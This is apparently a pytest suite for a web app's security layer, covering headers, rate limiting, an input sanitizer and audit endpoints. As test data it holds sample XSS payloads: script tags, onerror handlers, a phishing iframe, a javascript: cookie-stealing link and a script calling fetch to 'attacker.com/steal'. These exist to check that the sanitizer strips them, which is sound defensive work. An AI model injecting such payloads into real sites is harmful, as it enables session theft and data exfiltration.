"""
Phase 15 Test Suite — Security Hardening, Rate Limiting & Input Sanitization.

Tests:
1. Defensive security headers (X-Frame-Options, X-Content-Type-Options, CSP, HSTS, Referrer-Policy).
2. Rate limit telemetry headers (X-RateLimit-Limit, X-RateLimit-Remaining) present on requests.
3. Rate limit enforcement (HTTP 429 Too Many Requests and Retry-After header on burst limit breach).
4. Direct input sanitization helper (neutralizes scripts, event handlers, iframes, javascript: URIs).
5. Input sanitization preview endpoint (POST /security/sanitize).
6. Security audit report endpoint (GET /security/audit).
"""

import pytest
from app.core.sanitizer import sanitize_text, sanitize_data
from app.core.rate_limiter import rate_limiter


def test_security_headers_present_on_responses(client):
    """Verify production defensive HTTP headers are attached to responses."""
    res = client.get("/health")
    assert res.status_code == 200
    headers = res.headers

    assert headers.get("X-Frame-Options") == "DENY"
    assert headers.get("X-Content-Type-Options") == "nosniff"
    assert headers.get("X-XSS-Protection") == "1; mode=block"
    assert headers.get("Referrer-Policy") == "strict-origin-when-cross-origin"
    assert "Strict-Transport-Security" in headers
    assert "max-age" in headers["Strict-Transport-Security"]
    assert "Content-Security-Policy" in headers
    assert "frame-ancestors 'none'" in headers["Content-Security-Policy"]
    assert "Permissions-Policy" in headers


def test_rate_limit_headers_attached_to_api_requests(client):
    """Verify rate limit headers (X-RateLimit-Limit, X-RateLimit-Remaining) are returned."""
    res = client.get("/api/v1/security/audit")
    assert res.status_code == 200
    assert "X-RateLimit-Limit" in res.headers
    assert "X-RateLimit-Remaining" in res.headers
    assert int(res.headers["X-RateLimit-Remaining"]) >= 0


def test_rate_limiting_enforces_429_on_threshold_breach(client):
    """Verify that exceeding rate limits returns 429 Too Many Requests with Retry-After."""
    rate_limiter.reset()

    # The dedicated test endpoint allows 3 requests per 60 seconds
    res1 = client.get("/api/v1/security/rate-limit-test")
    assert res1.status_code == 200

    res2 = client.get("/api/v1/security/rate-limit-test")
    assert res2.status_code == 200

    res3 = client.get("/api/v1/security/rate-limit-test")
    assert res3.status_code == 200

    # 4th request exceeds the limit
    res4 = client.get("/api/v1/security/rate-limit-test")
    assert res4.status_code == 429
    assert "Retry-After" in res4.headers
    assert "rate limit exceeded" in res4.json()["detail"].lower()

    rate_limiter.reset()


def test_input_sanitizer_removes_dangerous_vectors():
    """Verify input sanitizer neutralizes scripts, event handlers, and iframes."""
    # 1. Script injection
    malicious_script = "Hello <script>alert('xss');</script>world"
    cleaned = sanitize_text(malicious_script)
    assert cleaned == "Hello world"
    assert "<script>" not in cleaned

    # 2. Inline event handlers & error triggers
    malicious_event = '<img src="x" onerror="alert(1)" onload="evil()">'
    cleaned = sanitize_text(malicious_event)
    assert "onerror" not in cleaned
    assert "alert" not in cleaned

    # 3. Iframe embed injection
    malicious_iframe = "Here is my profile: <iframe src='https://malicious.com/phish'></iframe> Done."
    cleaned = sanitize_text(malicious_iframe)
    assert "iframe" not in cleaned
    assert "malicious.com" not in cleaned

    # 4. Javascript pseudo-protocol
    malicious_proto = "<a href='javascript:stealCookies()'>Click me</a>"
    cleaned = sanitize_text(malicious_proto)
    assert "javascript:" not in cleaned

    # 5. Nested data structure sanitization
    payload = {
        "title": "Engineer <script>hack()</script>",
        "skills": ["Python", "<b onclick='bad()'>FastAPI</b>"],
        "metadata": {"bio": "<iframe src='evil.com'></iframe>Clean bio"}
    }
    sanitized = sanitize_data(payload)
    assert sanitized["title"] == "Engineer"
    assert sanitized["skills"] == ["Python", "FastAPI"]
    assert sanitized["metadata"]["bio"] == "Clean bio"


def test_sanitize_preview_api_endpoint(client):
    """POST /api/v1/security/sanitize strips threats and flags threat detection."""
    # With threats
    res = client.post("/api/v1/security/sanitize", json={
        "input_text": "Senior Backend Dev <script>fetch('//attacker.com/steal')</script>"
    })
    assert res.status_code == 200
    data = res.json()
    assert data["sanitized"] == "Senior Backend Dev"
    assert data["threats_neutralized"] is True

    # Without threats
    res_clean = client.post("/api/v1/security/sanitize", json={
        "input_text": "Full Stack Engineer with 5 years experience in Python and TypeScript."
    })
    assert res_clean.status_code == 200
    clean_data = res_clean.json()
    assert clean_data["threats_neutralized"] is False
    assert clean_data["sanitized"] == clean_data["original"]


def test_security_audit_endpoint(client):
    """GET /api/v1/security/audit returns hardened posture status."""
    res = client.get("/api/v1/security/audit")
    assert res.status_code == 200
    audit = res.json()
    assert audit["status"] == "hardened"
    assert audit["rate_limiting_enabled"] is True
    assert audit["security_headers_enabled"] is True
    assert "X-Frame-Options" in audit["active_headers"]
    assert "Strict-Transport-Security" in audit["active_headers"]
    assert audit["input_sanitization_active"] is True
